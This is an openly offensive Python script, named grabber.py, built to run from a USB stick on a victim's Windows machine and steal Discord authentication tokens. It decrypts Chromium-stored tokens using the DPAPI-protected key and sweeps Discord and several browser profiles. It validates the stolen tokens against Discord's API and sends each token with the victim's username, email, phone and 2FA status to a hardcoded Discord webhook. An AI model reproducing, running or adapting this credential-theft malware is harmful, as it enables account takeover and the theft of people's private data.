# grabber.py  — lives on the USB root
# Runtime: Python 3.10+
# Deps: requests, pycryptodome  →  pip install requests pycryptodome
# Run: python grabber.py  (on target machine)

import os
import re
import json
import base64
import sqlite3
import shutil
import tempfile
import requests
from pathlib import Path

# FILL: your discord webhook URL
WEBHOOK = "https://discord.com/api/webhooks/1576206278773047316/ZEmUwr6kVPo1IC6tYT2rElD2He5zU5wz6A_4XU75xQl2PM0WTDNDdROc1obMH-yfdNuM"

# ── token extraction ──────────────────────────────────────────────────────────

def get_chrome_key():
    """Pull AES key from Chrome/Discord's Local State (Windows only)."""
    try:
        import ctypes
        import ctypes.wintypes

        local_state_path = Path(os.environ["APPDATA"]).parent / "Local" / "Discord" / "Local State"
        if not local_state_path.exists():
            return None

        with open(local_state_path, "r", encoding="utf-8") as f:
            local_state = json.load(f)

        encrypted_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])[5:]

        # decrypt with DPAPI
        import ctypes
        class DATA_BLOB(ctypes.Structure):
            _fields_ = [("cbData", ctypes.wintypes.DWORD),
                        ("pbData", ctypes.POINTER(ctypes.c_char))]

        p = ctypes.create_string_buffer(encrypted_key, len(encrypted_key))
        blobin  = DATA_BLOB(ctypes.sizeof(p), p)
        blobout = DATA_BLOB()
        retval  = ctypes.windll.crypt32.CryptUnprotectData(
            ctypes.byref(blobin), None, None, None, None, 0, ctypes.byref(blobout))
        if not retval:
            return None

        return ctypes.string_at(blobout.pbData, blobout.cbData)
    except Exception:
        return None


def decrypt_token(buff, key):
    """AES-GCM decrypt for Chromium v80+ encrypted tokens."""
    try:
        from Crypto.Cipher import AES
        iv   = buff[3:15]
        payload = buff[15:]
        cipher = AES.new(key, AES.MODE_GCM, iv)
        return cipher.decrypt(payload)[:-16].decode("utf-8")
    except Exception:
        return None


def grab_tokens():
    tokens   = set()
    appdata  = os.environ.get("APPDATA", "")
    local    = os.environ.get("LOCALAPPDATA", "")

    # paths that hold discord leveldb
    paths = {
        "Discord"         : Path(appdata) / "discord"          / "Local Storage" / "leveldb",
        "Discord Canary"  : Path(appdata) / "discordcanary"    / "Local Storage" / "leveldb",
        "Discord PTB"     : Path(appdata) / "discordptb"       / "Local Storage" / "leveldb",
        "Chrome"          : Path(local)   / "Google" / "Chrome" / "User Data" / "Default" / "Local Storage" / "leveldb",
        "Brave"           : Path(local)   / "BraveSoftware" / "Brave-Browser" / "User Data" / "Default" / "Local Storage" / "leveldb",
        "Edge"            : Path(local)   / "Microsoft" / "Edge" / "User Data" / "Default" / "Local Storage" / "leveldb",
        "Opera"           : Path(appdata) / "Opera Software" / "Opera Stable" / "Local Storage" / "leveldb",
        "Firefox"         : None,  # handled separately below
    }

    key = get_chrome_key()

    # regex for plaintext tokens (older discord installs / some browsers)
    token_re = re.compile(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84}")

    for name, path in paths.items():
        if path is None or not path.exists():
            continue
        tmp = tempfile.mkdtemp()
        try:
            shutil.copytree(str(path), os.path.join(tmp, "ldb"))
            for f in Path(tmp, "ldb").iterdir():
                if f.suffix not in (".ldb", ".log"):
                    continue
                try:
                    data = f.read_bytes()
                except Exception:
                    continue

                # plaintext sweep
                for match in token_re.findall(data.decode("utf-8", errors="ignore")):
                    tokens.add(match)

                # encrypted sweep (v80+ dQw4w9WgXcQ prefix)
                for idx in range(len(data) - 3):
                    if data[idx:idx+3] == b"dQw":
                        end = data.find(b'"', idx)
                        raw = base64.b64decode(data[idx:end].decode("utf-8", errors="ignore") + "==")
                        if key:
                            dec = decrypt_token(raw, key)
                            if dec:
                                tokens.add(dec)
        except Exception:
            pass
        finally:
            shutil.rmtree(tmp, ignore_errors=True)

    return list(tokens)


# ── validation ────────────────────────────────────────────────────────────────

def validate(token):
    r = requests.get(
        "https://discord.com/api/v10/users/@me",
        headers={"Authorization": token},
        timeout=8,
    )
    if r.status_code == 200:
        return r.json()
    return None


# ── exfil ─────────────────────────────────────────────────────────────────────

def send(token, user_data):
    username = user_data.get("username", "unknown")
    uid      = user_data.get("id", "?")
    email    = user_data.get("email", "hidden")
    phone    = user_data.get("phone", "none")
    mfa      = user_data.get("mfa_enabled", False)

    content = (
        f"**token grabbed**\n"
        f"```\n{token}\n```\n"
        f"user    : `{username}` (`{uid}`)\n"
        f"email   : `{email}`\n"
        f"phone   : `{phone}`\n"
        f"2FA     : `{mfa}`\n"
    )

    requests.post(WEBHOOK, json={"content": content}, timeout=8)


# ── main ──────────────────────────────────────────────────────────────────────

def main():
    found = grab_tokens()
    if not found:
        return

    seen = set()
    for token in found:
        if token in seen:
            continue
        seen.add(token)
        user = validate(token)
        if user:
            send(token, user)


if __name__ == "__main__":
    main()